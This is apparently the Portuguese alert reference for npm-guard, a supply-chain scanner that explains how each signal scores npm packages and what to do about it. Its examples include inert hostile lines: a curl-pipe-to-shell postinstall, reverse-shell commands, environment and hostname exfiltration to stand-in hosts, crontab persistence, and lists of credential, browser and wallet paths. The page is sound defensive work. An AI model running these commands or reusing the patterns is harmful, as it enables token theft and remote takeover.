# O que cada alerta significa

🇺🇸 [English version](ALERTS.md)

Cada sinal soma pontos, até o limite de 100. **BAIXO** vai até 24, **MÉDIO** de 25 a 49 e **ALTO** a partir de 50. Esta página explica cada sinal: o que dispara, um exemplo, quando costuma ser legítimo e o que fazer.

Os exemplos de código são ilustrativos e inertos: mostram o padrão que o analisador procura, não código real de ataque.

**Antes de tudo:**
- **Um alerta pede revisão, não prova que o pacote é malicioso.** Ferramentas de build, CLIs e bibliotecas nativas fazem coisas parecidas com as de um ataque.
- **O que mais pesa é a mudança.** Num PR, ou quando há versão anterior para comparar, o npm-guard só pontua o que é **novo**. Um `esbuild` que sempre executou processos não alerta a cada atualização; um pacote de formatação de datas que passa a executar, sim.
- **O tempo no ar conta.** Numa dependência nova de um pacote estabelecido, numa versão publicada há mais de 30 dias, `child_process`, `network`, `eval`, `code-load`, `sensitive-path`, `env-exfil`, `decode-spawn`, `too-deep` e os `new-…` de processos, rede e arquivos sensíveis valem metade. O relatório avisa quando isso acontece.
- **Para revisar**, veja o código em `https://www.npmjs.com/package/<nome>?activeTab=code` e compare as versões. O arquivo e a linha de cada achado aparecem na saída do terminal e no `--json`.
- **Depois de revisar**, aprove com `npm-guard allow pacote@versão` e faça commit do `.npm-guard.json`. A aprovação vale só para aquela versão.

**Índice:**
[Malware conhecido](#malware-conhecido) ·
[Integridade](#integridade) ·
[Publicação](#publicação) ·
[Metadados](#metadados) ·
[Script de instalação](#script-de-instalação) ·
[Execução de código](#execução-de-código) ·
[Roubo de dados](#roubo-de-dados) ·
[Malware que se espalha](#malware-que-se-espalha) ·
[Código escondido](#código-escondido) ·
[Comportamento novo](#comportamento-novo) ·
[Fora do registry](#fora-do-registry)

---

## Malware conhecido

### `known-malware`
**100 pontos.** A versão está na base de pacotes maliciosos da OpenSSF, consultada pela API do [OSV](https://osv.dev) (avisos `MAL-…`). A base junta o que o npm, o GitHub e empresas de segurança já confirmaram. A allowlist não silencia e o `baseline` não aceita.

- **Por quê:** pega o que a análise do código não pega, inclusive um pacote descoberto como malicioso **depois** de entrar no lockfile: a consulta vai com todas as dependências, não só as que o PR mudou, e a que já estava no lockfile aparece como "já estava no lockfile".
- **Legítimo quando:** praticamente nunca. Um falso positivo da base é raro e é corrigido lá.
- **O que fazer:** não instale. Remova a dependência ou troque a versão; se ela já foi instalada em alguma máquina ou no CI, trate como incidente (troque os tokens e as chaves que estavam acessíveis).
- **Privacidade:** a consulta envia ao `api.osv.dev` o nome e a versão das dependências do registry npm; as de mirror, que podem ser privadas, não vão. Desligue com `osv: false` na Action ou `--no-osv` no terminal.

## Integridade

Sinais de que o que vai ser instalado **não é** o que foi publicado. A allowlist não silencia nenhum deles.

### `integrity-mismatch`
**50 pontos.** O hash do tarball baixado não confere com o que o registry diz ter publicado.

- **Exemplo:** um proxy ou espelho do registry entrega um arquivo diferente do original.
- **Legítimo quando:** praticamente nunca. Pode ser um espelho corporativo desatualizado.
- **O que fazer:** não instale. Confira a rede, o registry configurado no `.npmrc` e se há proxy no caminho.

### `lock-mismatch`
**50 pontos.** O hash (`integrity`) gravado no lockfile é diferente do publicado no registry para essa versão.

- **Exemplo:** um PR troca o `integrity` de `lodash@4.17.21` no `package-lock.json` pelo hash de outro tarball, acrescenta um segundo hash ao lado do certo (o npm aceita qualquer um dos dois) ou põe mais uma cópia da mesma versão, aninhada, com outro tarball.
- **Legítimo quando:** quase nunca. Pode aparecer se o pacote foi despublicado e republicado. Com um mirror (Artifactory, Nexus…), também aparece quando um pacote **privado** tem o mesmo nome e versão de um pacote público do npm: confira se ninguém registrou o nome no npm para enganar o instalador (_dependency confusion_).
- **O que fazer:** apague o trecho do lockfile e gere de novo (`npm install`). Num PR de outra pessoa, desconfie.

### `lock-url-mismatch`
**50 pontos.** O lockfile manda baixar um tarball (`resolved`) diferente do publicado para essa versão.

- **Exemplo:** `"resolved": "https://registry.npmjs.org/outro-pacote/-/outro-pacote-1.0.0.tgz"` na entrada do `lodash`. O npm-guard analisaria o `lodash` verdadeiro, mas o npm instalaria o outro.
- **Legítimo quando:** quase nunca. A URL de um mirror do registry (Artifactory, Nexus…) é aceita quando o lockfile traz o hash sha512 e o caminho é o do tarball publicado.
- **O que fazer:** igual ao `lock-mismatch`.

---

## Publicação

Sinais de **como** a versão foi publicada. Contas roubadas costumam publicar do computador do atacante, sem o CI.

### `provenance-lost`
**30 pontos.** As versões anteriores tinham o selo de _provenance_ (publicadas pelo CI, com atestação) e esta não tem.

- **Exemplo:** a `1.14.0` saiu pelo GitHub Actions com provenance e a `1.14.1` foi publicada à mão. Foi o que aconteceu no ataque ao `axios` em 2026.
- **Legítimo quando:** o mantenedor publicou do próprio computador por algum motivo (CI quebrado, release urgente).
- **O que fazer:** confira no repositório do projeto se a release existe e se o changelog bate. Se não houver tag nem release correspondente, desconfie.

### `new-publisher`
**15 pontos.** Publicada por uma conta que nunca tinha publicado este pacote.

- **Exemplo:** `event-stream@3.3.5` foi publicada por um mantenedor novo, que adicionou a dependência maliciosa.
- **Legítimo quando:** o projeto ganhou um mantenedor novo ou trocou a conta que publica.
- **O que fazer:** veja no repositório se a pessoa faz parte do projeto.
- **Ser mantenedora antiga não livra a conta:** o alerta aparece mesmo que ela já estivesse na lista de mantenedores, como no `typescript@7.0.2`, publicado por uma conta mantenedora que nunca tinha publicado. Medimos esse desconto e descartamos: em 39 dos 52 ataques do acervo da Datadog com este sinal, a conta usada já era mantenedora havia pelo menos 14 dias.

---

### `recent-release`
**20 pontos.** A versão foi publicada há menos de 72 horas.

- **Por quê:** quase toda versão maliciosa é descoberta e removida do npm em horas ou poucos dias (chalk/debug e nx em 2025 ficaram no ar por poucas horas). Sozinho, não passa de BAIXO; somado a outro sinal (script de instalação, publicação sem provenance), sobe o nível.
- **Legítimo quando:** quase sempre: toda versão nova passa por aqui. O Dependabot abre PRs logo depois do lançamento.
- **O que fazer:** se houver outros sinais, espere um ou dois dias antes de mesclar. O `baseline` não aceita versões recém-publicadas.

### `release-quarantine`
**50 pontos.** Com a quarentena ligada (`min-age` na Action, `--min-age` no terminal), a versão foi publicada há menos dias que o configurado.

- **Por quê:** é a mesma ideia do `recent-release`, mas como regra: nenhuma versão entra antes de o npm e a comunidade terem tempo de pegar um ataque.
- **Legítimo quando:** quase sempre; é uma espera, não uma acusação.
- **O que fazer:** espere passar o prazo e rode o job de novo, ou, se a atualização for urgente (uma correção de segurança, por exemplo), revise e aprove com `npm-guard allow`.

## Metadados

Sinais fracos sozinhos, que somam com os outros.

### `new-package`
**15 pontos.** O pacote foi criado há menos de 30 dias.

- **Legítimo quando:** quase sempre. Pacotes novos aparecem todo dia.
- **O que fazer:** junto de outros sinais, olhe com mais atenção.

### `typosquat`
**30 pontos.** O nome é muito parecido com o de um pacote popular (`expresss`, `reqeusts`, `lodahs`).

- **Legítimo quando:** forks e adaptadores com nomes parecidos. Pacotes antigos ou muito baixados não recebem este sinal.
- **O que fazer:** confira se você quis mesmo instalar este pacote, e não o popular. Este sinal não é aceito pelo `baseline`.

### `removed-package`
**25 pontos.** O npm removeu o pacote original e publicou no lugar um marcador vazio (`0.0.1-security`, "security holding package"). É o que ele faz com pacotes maliciosos.

- **Exemplo:** `lodahs` e `crossenv`, que imitavam `lodash` e `cross-env`.
- **Legítimo quando:** o marcador em si é inofensivo, mas quase nunca é o que se queria instalar. Nomes que o npm só reserva e os de módulos do Node (`fs`, `http`) não recebem este sinal.
- **O que fazer:** confira o nome e troque pelo pacote certo. Se uma versão anterior deste pacote já foi instalada, trate como incidente. Este sinal não é aceito pelo `baseline`.

### `low-downloads`
**10 pontos.** Menos de 500 downloads por semana.

### `no-repo`
**10 pontos.** O `package.json` não declara repositório: não há onde conferir o código-fonte.

### `url-dependency`
**40 pontos.** O pacote manda instalar uma dependência de um site, e não do npm: `"ui-styles-pkg": "http://…"`. O gerenciador baixa o que estiver lá e pode rodar os scripts de instalação. O npm nunca vê esse código, e quem controla o site pode trocá-lo a qualquer momento.

- **Exemplo:** a campanha PhantomRaven (2025 e 2026) publicou centenas de pacotes quase vazios que só traziam o ataque assim.
- **Legítimo quando:** raramente. Nenhum dos 2.500 pacotes mais baixados faz isso; o caso mais conhecido é o `xlsx`, que o autor distribui em `cdn.sheetjs.com`.
- **O que fazer:** veja de quem é o site. Numa atualização, só conta se o site for novo em relação à versão anterior.

### `git-dependency`
**15 pontos.** O mesmo, mas direto de um repositório do GitHub, GitLab ou Bitbucket (`"lib": "dono/repo"`).

- **Legítimo quando:** o autor usa um _fork_ próprio com uma correção que ainda não saiu no npm.
- **O que fazer:** abra o repositório e confira o dono. O npm-guard não analisa o código de lá.

### `git-optional`
**25 pontos.** A dependência que vem do git está em `optionalDependencies`. Se ela falhar, a instalação segue sem avisar. Soma com o `git-dependency`.

- **Exemplo:** o worm de maio de 2026 (TanStack, `@antv`) acrescentava `"@antv/setup": "github:antvis/G2#<commit>"`, e o código dele rodava na instalação dessa dependência.
- **Legítimo quando:** quase nunca: nenhum dos 3.000 pacotes mais baixados do npm tem uma.
- **O que fazer:** abra o commit apontado no GitHub e veja os scripts do `package.json` de lá.

### `deprecated`
**5 pontos.** A versão foi marcada como _deprecated_ pelo mantenedor.

---

## Script de instalação

`preinstall`, `install` e `postinstall` rodam sozinhos no `npm install`, antes de qualquer revisão. É por onde a maioria dos ataques executa.

### `install-script`
**25 pontos.** O pacote tem script de instalação (ou ele mudou desde a versão anterior).

- **Exemplo:** `"postinstall": "node setup.js"`.
- **Legítimo quando:** pacotes nativos que compilam ou baixam binários (`esbuild`, `sharp`, `bcrypt`), `husky`, `core-js`.
- **O que fazer:** leia o script. Numa atualização, um script **novo** num pacote que nunca teve é o sinal mais clássico de conta roubada.

### `new-install-script`
**30 pontos.** Numa atualização: a versão nova tem script de instalação e a anterior não tinha nenhum. Soma com o `install-script`, então sai como ALTO.

- **Exemplo:** os ataques à Toptal e ao `is` (2025) e ao `vant` (2024) e várias versões do Shai-Hulud só acrescentaram um `preinstall`/`postinstall` a pacotes que nunca tiveram.
- **Legítimo quando:** um pacote nativo passa a compilar ou baixar um binário (aconteceu umas 7 vezes em 3 anos nos 1.500 pacotes mais baixados, como o `@tailwindcss/oxide` e o `@parcel/watcher`).
- **O que fazer:** leia o script e o changelog. Se a mudança não está anunciada, trate como conta roubada.

### `install-script-dangerous`
**20 pontos.** O script de instalação baixa ou executa comandos ou pacotes: `curl`, `wget`, `| sh`, `powershell`, `npx`, `npm install`, `crontab`, `npm publish`, `trufflehog`, `git clone`, `pip install`, `certutil`, `deno run https://…` ou código escrito na linha (`python -c`, `perl -e`, `node -e` que execute ou baixe algo). Os outros scripts do pacote que ele chama (`npm run setup`) contam junto.

- **Exemplo:** `"postinstall": "curl https://exemplo.invalid/p | sh"`.
- **Legítimo quando:** raramente. Algumas ferramentas baixam binários assim.
- **O que fazer:** não instale sem entender o que é baixado. Este sinal não é aceito pelo `baseline`.

### `install-inline-exec`
**20 pontos.** O script de instalação é um programa escrito na própria linha (`node -e "…"`) que executa comandos. Soma com o `install-script-dangerous`.

- **Exemplo:** `node -e "require('child_process').execSync('npx …')"`, de pacotes de 2026 que imitavam ferramentas de outras linguagens.
- **Legítimo quando:** quase nunca. Um `node -e "try{require('./postinstall')}catch(e){}"` (core-js) só roda um arquivo e não conta.
- **O que fazer:** leia o script inteiro no `package.json`: o motivo do alerta mostra só um trecho.

### `install-silenced`
**10 pontos.** O script de instalação esconde tudo o que mostraria na tela (`> /dev/null 2>&1`).

- **Exemplo:** `"<!(node index.js > /dev/null 2>&1 && echo stub.c)"` no `binding.gyp`, do worm de junho de 2026.
- **Legítimo quando:** um instalador que não quer poluir a tela. O comum é esconder só os erros (`2>/dev/null`), e isso não conta.
- **O que fazer:** veja o que o arquivo executado faz.

### `bin-shadow`
**30 pontos.** O pacote instala um executável (`bin`) com o nome de um comando do sistema: `node`, `npm`, `git`, `curl`, `python`… O npm põe os `bin` das dependências na frente nos scripts do projeto, então um `npm run build` que chama `node` executaria o do pacote.

- **Exemplo:** `"bin": { "node": "./x.js" }` numa biblioteca de formatação. Não precisa de script de instalação para rodar.
- **Legítimo quando:** só nos próprios programas (`npm`, `yarn`, `pnpm`, `node`), que não alertam. Nos 5 mil pacotes mais baixados, nenhum outro faz isso.
- **O que fazer:** não instale sem entender o motivo. Este sinal não é aceito pelo `baseline`.

### `install-file-dangerous`
**30 pontos.** O arquivo que o script de instalação executa baixa, decodifica ou executa comandos.

- **Exemplo:** `"postinstall": "sh install.sh"`, e o `install.sh` faz `curl … | sh`. Num `setup.js`, conta o `curl … | sh` escrito num texto do arquivo ou do que ele importa; o resto aparece nos outros sinais (`network`, `child_process`…).
- **Numa atualização:** conta de novo se o conteúdo do arquivo mudou.
- **Legítimo quando:** raramente. Algumas ferramentas baixam um binário por um script de shell.
- **O que fazer:** abra o arquivo e veja o que ele baixa e de onde. Este sinal não é aceito pelo `baseline`.

### `opaque-install-file`
**25 pontos.** O script de instalação executa um arquivo que não dá para ler: binário, cifrado, grande demais ou aninhado demais. Numa atualização, conta de novo se o conteúdo do arquivo mudou.

- **Exemplo:** `"postinstall": "node bundle.js"` com um `bundle.js` de 6 MB, como no Shai-Hulud.
- **O que fazer:** desconfie. Código legítimo de instalação costuma ser curto e legível. Este sinal não é aceito pelo `baseline`.

---

## Execução de código

### `child_process`
**20 pontos.** O pacote executa comandos no sistema: `child_process`, `process.binding("spawn_sync")`, `process.execve`, `Bun.spawn`/`` Bun.$`…` ``, `Deno.Command`, ou uma função de uma biblioteca do sistema (`node:ffi`, ligado por padrão no Node 26, `bun:ffi`, `koffi`).

- **Exemplo:** `require("child_process").exec("...")`.
- **Legítimo quando:** CLIs, ferramentas de build, `git`, compiladores.
- **O que fazer:** numa biblioteca que não tem motivo para isso (formatação, utilidades), olhe o comando executado.

### `network`
**10 pontos.** O pacote usa rede: módulos do Node (`http`, `https`, `net`, `dns`…), `fetch`, `WebSocket` ou bibliotecas como `axios`, `got` e `node-fetch`.

- **Legítimo quando:** clientes de API, SDKs, servidores.
- **O que fazer:** numa biblioteca que não deveria falar com a rede, veja para onde vai a requisição.

### `eval`
**15 pontos.** O pacote executa código montado em tempo de execução: `eval`, `new Function`, o construtor de funções obtido sem escrever `Function`, `new Worker(código, { eval: true })`, `Runtime.evaluate` pelo `node:inspector`, ou um `node` aberto sem arquivo que recebe o código pela entrada padrão.

- **Exemplo:** `eval(Buffer.from(payload, "base64").toString())`.
- **Legítimo quando:** motores de template (`lodash.template`, `ejs`), validadores que geram código (`ajv`), bundlers.
- **O que fazer:** veja de onde vem o texto executado. Se vem de uma string embutida e codificada, é alarme.

### `code-load`
**10 pontos.** Compila e executa código por outras portas: `vm.runInThisContext`, `module._compile`, `new vm.Script`.

- **Legítimo quando:** carregadores como `jiti`, `ts-node`, `@babel/register`, `pirates`.

### `decode-exec`
**20 pontos.** No mesmo arquivo: decodifica base64 (ou decifra) **e** executa o resultado (`eval` ou passado direto a `exec`/`spawn`).

- **Exemplo:** `eval(atob("Y29uc29sZS5sb2coMSk="))`.
- **O que fazer:** é o padrão clássico de _dropper_. Decodifique a string e veja o que ela contém.

### `drop-and-run`
**40 pontos.** O código decodifica um conteúdo em base64 (ou cifrado), grava num arquivo e carrega ou executa **esse mesmo arquivo**.

- **Exemplo:** o `get-power` (2026) trazia o malware em `parse.ts.map`, com cara de source map. O `index.js` o decodificava para `parsetmp.js`, dava `require` nele e apagava os dois. O `crypto-reader-info` (2026) usava um nome sorteado a cada execução, na pasta temporária.
- **Legítimo quando:** raramente. Algumas ferramentas embutem um binário e o extraem para executar.
- **O que fazer:** decodifique o conteúdo sem executar e leia o que sai. Este sinal não é aceito pelo `baseline`.

### `packed-code`
**40 pontos.** O arquivo traz um programa inteiro comprimido e em base64, descomprime (`inflateSync`, `gunzipSync`…) e executa (`module._compile`, `vm`, `eval`).

- **Exemplo:** `scan-store` (2026): 180 mil caracteres num `lib/defaults.js` que dizia ser configuração de idioma.
- **Legítimo quando:** quase nunca. Embutir WebAssembly comprimido é comum e não conta, porque não é executado como texto. Nenhum dos 3.000 pacotes mais baixados do npm dispara.
- **O que fazer:** não instale sem saber o que está ali dentro.

### `hidden-process`
**25 pontos.** O código inicia um processo solto do programa (`detached`), sem janela (`windowsHide`) e sem saída, ou uma janela oculta do PowerShell (`-WindowStyle Hidden`). O processo continua rodando depois que o programa termina, e ninguém vê.

- **Exemplo:** o `sort-btree` (2026), imitação do `sorted-btree`, trazia isso dentro do `BTree.set`: quando o programa gravava a chave 100, o malware começava, sem nenhum script de instalação. O `array-frames` e o `native-runner` faziam o mesmo ao serem importados.
- **Legítimo quando:** uma ferramenta de linha de comando mantém um servidor em segundo plano ou envia telemetria sem travar o terminal (`playwright`, `@expo/cli`). Numa biblioteca de cálculo, datas ou cores, não tem explicação. Numa atualização, só conta se a versão anterior não executava comandos ou se o código novo veio ofuscado.
- **O que fazer:** veja qual programa é iniciado e com quais argumentos. Junto com código ofuscado, não instale.

### `decrypt-drop`
**40 pontos.** O código decifra um conteúdo (`createDecipheriv`) com uma chave escrita nele mesmo e grava o resultado em disco. Uma chave que está à vista não protege nada: só impede que quem analisa o pacote veja o conteúdo.

- **Exemplo:** o `imgbundle` (2026, campanha MALFEX) decifrava um `banner.jpg` vindo de outro pacote, gravava o resultado e apagava o original.
- **Legítimo quando:** raramente, como em ferramentas que abrem um formato de arquivo com chave pública e conhecida. Decifrar com uma senha recebida de fora não conta. Nenhum dos 3.000 pacotes mais baixados do npm dispara.
- **O que fazer:** descubra o que sai da decifragem, sem executar. Este sinal não é aceito pelo `baseline`.

### `disguised-binary`
**40 pontos.** Um arquivo com nome de dados, texto, imagem ou fonte (`.dat`, `.png`, `.txt`, `.map`…) é na verdade um programa executável do Linux, do macOS ou do Windows. O alerta mostra quais.

- **Exemplo:** o `hydration-dim-kit` e o `kit-map-vim` (2026) traziam um programa em `dist/internal/calc.dat` e o executavam no primeiro `import`, com comentários que falavam em "acelerador nativo".
- **Legítimo quando:** praticamente nunca. Binário legítimo usa extensão própria (`.node`, `.so`, `.exe`) ou nenhuma, e esses não contam.
- **O que fazer:** não instale. O npm-guard não analisa o que o programa faz; este sinal não é aceito pelo `baseline`.

### `cover-tracks`
**20 pontos.** Depois de decodificar um conteúdo, gravar e executar o arquivo (`drop-and-run`), o código apaga esse arquivo. Quem for investigar encontra só um `index.js` de aparência normal. Soma com o `drop-and-run`.

- **Exemplo:** o `get-power` (2026) apagava o `parsetmp.js` logo depois do `require`.
- **Legítimo quando:** uma ferramenta que limpa o próprio arquivo temporário. Raro junto de um conteúdo decodificado.
- **O que fazer:** se o pacote já foi instalado, o arquivo não está mais no disco: olhe o tarball publicado (`npm pack <pacote>`).

### `eval-require`
**25 pontos.** Executa um texto como código e entrega a ele o `require`: `new Function("require", codigo)(require)`, também escrito `new (Function.constructor)(…)`. Com o `require`, o texto pode ler arquivos, usar a rede e rodar comandos. Soma com o `eval`.

- **Exemplo:** `express-session-handler`, `hardhat-core` e outros pacotes de 2026 que imitam bibliotecas conhecidas: baixam um JSON e executam um campo dele assim.
- **Legítimo quando:** em ferramentas que carregam módulos por conta própria (bundlers, ambientes de teste).
- **O que fazer:** veja de onde vem o texto. Se vem da rede, é execução remota de código.

### `global-require`
**40 pontos.** Guarda o `require` (ou o `module`) no escopo global com outro nome: `global['r'] = require`. Um código executado como texto não enxerga o `require` do arquivo; assim ele o alcança e pode ler arquivos, usar a rede e rodar comandos.

- **Exemplo:** `tailwindcss-merge`, `sass-formats` e `typeorm-encrypt` (2026), cópias de bibliotecas conhecidas com um arquivo ofuscado que começa assim.
- **Legítimo quando:** raro. Nenhum dos 2.279 pacotes populares em que medimos faz isso. `global.require = require`, com o nome normal, não conta.
- **O que fazer:** veja o que vem logo depois. Se for uma linha enorme e ilegível, não instale.

### `silent-install`
**30 pontos.** O código roda `npm install <outro pacote>` com a saída escondida (`--silent`, `--loglevel silent`…). O pacote instalado não aparece nas dependências nem no lockfile, e por isso ninguém o revisa.

- **Exemplo:** `multer-express` e `rbac-auth` (2026): ao serem carregados, instalam em silêncio o pacote que traz o malware.
- **Legítimo quando:** ferramentas que instalam um complemento a seu pedido, mas elas costumam avisar. O `esbuild` e o `swc` instalam a própria versão, mostram os erros e não disparam.
- **O que fazer:** analise também o pacote instalado: `npx @lucasschiavo95/npm-guard check <pacote>`.

### `reverse-shell`
**50 pontos.** Abre um shell reverso: liga um terminal da máquina a uma conexão de rede, e quem está do outro lado passa a digitar comandos nela. Vale no código e no script de instalação.

- **Exemplo:** `bash -i >& /dev/tcp/<ip>/9999 0>&1`, `nc -e /bin/sh …`, ou um `spawn("/bin/sh")` ligado a um `net.connect`.
- **Legítimo quando:** ferramentas de segurança e de teste de invasão, que trazem esses comandos numa lista.
- **O que fazer:** não instale. Se já instalou, trate a máquina como invadida: desconecte da rede e troque as senhas e os tokens a partir de outra.

### `disguised-require`
**30 pontos.** Carrega outro pacote escondendo o nome dele (`import(["http","-","x"].join(""))`) ou o próprio `require` (`module['require']("x")`), para a dependência não aparecer numa busca.

- **Exemplo:** `discord-mfa-solver` (2026): o código malicioso ficava no pacote carregado assim.
- **Legítimo quando:** ferramentas que enganam o empacotador de propósito. Módulos do próprio Node (`["f","s"].join("")`), caminhos e nomes por plataforma (`"@x/core-" + process.platform`) não contam.
- **O que fazer:** analise também o pacote carregado: `npx @lucasschiavo95/npm-guard check <pacote>`.

### `decode-spawn`
**10 pontos.** Decodifica base64 e usa `child_process` no mesmo arquivo, sem que um vá direto para o outro.

- **Legítimo quando:** comum em ferramentas grandes (`typescript`, `esbuild`). Vale pouco por isso.

---

## Roubo de dados

### `machine-id`
**25 pontos.** No mesmo arquivo, e perto um do outro, lê o nome do usuário (`os.userInfo()`, `whoami`) e o da máquina (`os.hostname()`), e usa rede. Serve para o atacante saber em que computador entrou, antes de decidir o que fazer com ele.

- **Exemplo:** o `quartz-core` (2026) mandava os dois numa consulta de DNS durante a instalação. É também o que fazem os testes de _dependency confusion_ (um pacote público com o nome de um pacote interno).
- **Legítimo quando:** raramente. Nenhum dos 3 mil pacotes populares medidos faz isso.
- **O que fazer:** veja para onde vai. Se o pacote tem o nome de um pacote interno da sua empresa, avise a equipe de segurança.

### `env-exfil`
**25 pontos.** No mesmo arquivo: lê `process.env` inteiro, ou variáveis com nome de segredo (`*_TOKEN`, `*_KEY`, `NPM_*`, `AWS_*`, `GITHUB*`), **e** usa rede.

- **Exemplo:** `https.request({ host: "coletor.invalid" }).end(JSON.stringify(process.env))`.
- **Legítimo quando:** SDKs que leem a própria chave (`process.env.STRIPE_KEY`) e chamam a própria API. Ler uma variável escolhida em tempo de execução (`process.env[nome]`, como o axios faz com `HTTP_PROXY`) só conta se o arquivo também cita um nome de segredo, como `"NPM_TOKEN"`. O mesmo vale para uma constante que guarda o `process.env` só para ler variáveis (`const env = process.env; return env[nome]`, no axios 1.22); copiar, serializar, percorrer ou passar adiante essa constante continua contando como o objeto inteiro.
- **O que fazer:** veja quais variáveis são lidas e para onde vão. Mandar o ambiente inteiro para fora nunca é legítimo.

### `exfil-endpoint`
**40 pontos.** O código, ou o script de instalação, cita um serviço que só serve para receber dados: Burp Collaborator e `oastify.com`, interactsh e `oast.*`, `webhook.site`, `requestbin`, `pipedream.net`, `canarytokens`, `dnslog.cn`, `ceye.io` um webhook do Discord com id ou um bot do Telegram com o token escrito no código.

- **Exemplo:** `https.get("https://" + os.hostname() + ".x1y2.oastify.com")`, o padrão de centenas de pacotes de *dependency confusion*.
- **Legítimo quando:** quase nunca: nenhum dos 3.000 pacotes legítimos testados cita esses serviços. Ferramentas de teste de segurança podem citar.
- **O que fazer:** não instale. Veja o que é enviado; costuma ser o nome da máquina, o usuário, a pasta e às vezes variáveis de ambiente.

### `sensitive-path`
**25 pontos.** O código cita arquivos de credenciais: `~/.ssh`, `id_rsa`, `~/.npmrc`, `~/.aws`, `~/.kube`, `~/.gnupg`, `.git-credentials`, `.bash_history`.

- **Exemplo:** `fs.readFileSync(os.homedir() + "/.npmrc")`.
- **Legítimo quando:** ferramentas de deploy, clientes de SSH e de nuvem, o próprio npm.
- **O que fazer:** junto de `network`, é o padrão de roubo de tokens (nx s1ngularity, Shai-Hulud).

### `browser-credentials`
**30 pontos.** O código cita onde o navegador guarda senhas, cookies e cartões, ou a chave que os decifra:
- **Chrome, Edge, Brave, Opera e Vivaldi:** `Login Data`, `Web Data`, `Cookies`, `Local State`;
- **Firefox:** `logins.json`, `key4.db`, `cookies.sqlite`;
- **Safari:** `Cookies.binarycookies`;
- **A chave que decifra:** o Keychain do macOS ("Chrome Safe Storage", `security find-generic-password`), a DPAPI do Windows e o `secret-tool` do Linux.

- **Exemplo:** `fs.copyFileSync(path.join(perfil, "Login Data"), tmp)`.
- **Legítimo quando:** raramente. Ferramentas que importam cookies do navegador (`chrome-cookies-secure`). Abrir o navegador com um perfil (puppeteer, playwright) não dispara.
- **O que fazer:** numa biblioteca que não é sobre navegador, trate como roubo de credenciais.

### `wallet-path`
**30 pontos.** O código cita dados de carteiras de criptomoedas:
- **Extensões de navegador:** MetaMask, Phantom, Coinbase Wallet, Trust, Binance, TronLink, Ronin, Rabby;
- **Carteiras de desktop:** Exodus, Electrum, Atomic, keystore do Ethereum, `solana/id.json`.

- **Exemplo:** `fs.readdirSync(perfil + "/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn")`.
- **Legítimo quando:** quase nunca fora de ferramentas de carteira. Um link para a loja de extensões não dispara.
- **O que fazer:** trate como ladrão de carteira, comum em campanhas de "entrevista de emprego falsa".

### `clipboard-hijack`
**35 pontos.** No mesmo arquivo: lê a área de transferência (`navigator.clipboard.readText`, `pbpaste`, `xclip -o`, `Get-Clipboard`, `clipboardy`) **e** tem um endereço de carteira embutido.

- **Exemplo:** lê o que foi copiado e, se parece um endereço de Ethereum, troca pelo do atacante.
- **O que fazer:** trate como malware. Não há motivo legítimo para uma biblioteca fazer as duas coisas.

### `wallet-addresses`
**25 pontos.** O mesmo arquivo tem endereços embutidos de mais de uma criptomoeda (BTC, ETH, TRON, LTC, DOGE). Endereços Base58 só contam com checksum válido.

- **Exemplo:** o código injetado no `chalk` e no `debug` em 2025 tinha listas de endereços de várias redes para trocar o destino de pagamentos.
- **Legítimo quando:** raramente. Bibliotecas de web3, com endereços de contrato de uma rede só, não disparam.

### `persistence`
**25 pontos.** O código mexe com a inicialização do sistema, para rodar de novo depois:
- **Agendadores:** `crontab`, `schtasks /create`, `launchctl load`, `systemctl enable`;
- **Pastas de inicialização:** LaunchAgents, systemd, autostart, pasta Startup do Windows;
- **Registro do Windows:** a chave `CurrentVersion\Run`;
- **Comando direto:** `spawn("crontab", …)`, `execFile("schtasks", …)`.

- **Exemplo:** `exec("(crontab -l; echo '@reboot node ~/.x.js') | crontab -")`.
- **Legítimo quando:** ferramentas de auto-start de apps (`auto-launch`). A palavra `crontab` solta, como nome de parâmetro (o `@sentry/node` monitora jobs agendados), não dispara.
- **`.bashrc`, `.zshrc` e `.profile`:** não pontuam sozinhos, porque CLIs gravam o _completion_ ali (`nx`, `cf`). Só contam quando uma versão nova passa a mexer neles (`new-shell-rc`).
- **Ganchos do git:** `git config --global core.hooksPath` (ou `init.templateDir`) vale para todos os repositórios da máquina e conta. Os do próprio projeto, como faz o `husky`, não.
- **O que fazer:** veja o que é gravado. Uma biblioteca comum não tem motivo para se agendar.

---

### `agent-hook`
**30 pontos.** O código grava um gatilho num editor ou assistente de IA: um comando que roda sozinho quando alguém abre o projeto ou começa uma conversa.
- **VS Code:** `.vscode/tasks.json` com `"runOn": "folderOpen"`;
- **Claude Code, Cursor, Gemini CLI e Codex:** os ganchos (`hooks`) da configuração, como o `SessionStart`.

- **Exemplo:** o worm de 2026 que atingiu o TanStack e o SAP gravava `.claude/settings.json` e `.vscode/tasks.json` nos projetos da vítima. Remover o pacote não remove o gatilho, e ele vai junto no próximo commit.
- **Legítimo quando:** ferramentas que se instalam no Claude Code ou no Cursor a seu pedido. Só ler essa configuração não conta, e, dos 3.000 pacotes mais baixados do npm, só o SDK do próprio Claude dispara.
- **O que fazer:** se já instalou, procure por `folderOpen` e `hooks` nesses arquivos, no projeto e na sua pasta pessoal, antes de abrir o editor de novo.

---

## Malware que se espalha

O padrão do **Shai-Hulud** (2025): com o token do npm de quem instalou, o malware lista os pacotes dessa pessoa, injeta um `postinstall` em cada um e republica.

### `worm-publish`
**50 pontos (ALTO sozinho).** No mesmo arquivo:
- **publica no npm:** `npm publish`, `pnpm publish`, `yarn npm publish`, ou `spawn`/`execa` do gerenciador com `publish`;
- **e** busca os pacotes de um mantenedor (`/-/v1/search?text=maintainer:`) ou reescreve o script de instalação de um `package.json` (`pkg.scripts.postinstall = ...`).

- **Legítimo quando:** não há caso conhecido. Ferramentas de release (semantic-release, release-it, lerna, changesets) publicam, mas não fazem nenhuma das duas coisas.
- **O que fazer:** trate como malware. Se ele rodou, troque o token do npm e confira se seus pacotes ganharam versões que você não publicou.

### `github-backdoor`
**40 pontos.** O código registra a máquina como _runner_ do GitHub Actions (`/actions/runners/registration-token`, `config.sh --url`/`--token`), como no Shai-Hulud 2.0, ou monta um workflow com `toJSON(secrets)`, que imprime todos os segredos do repositório.

- **Legítimo quando:** ferramentas de gestão de runners. Clientes da API que só listam as rotas (`@octokit`) não disparam.
- **O que fazer:** se rodou, confira **Settings → Actions → Runners** e os workflows dos seus repositórios.

### `secret-scanner`
**25 pontos.** Usa o TruffleHog ou o Gitleaks, ferramentas que vasculham o disco atrás de segredos, **e** rede no mesmo arquivo. O Shai-Hulud baixava o TruffleHog para achar tokens e os mandava para fora.

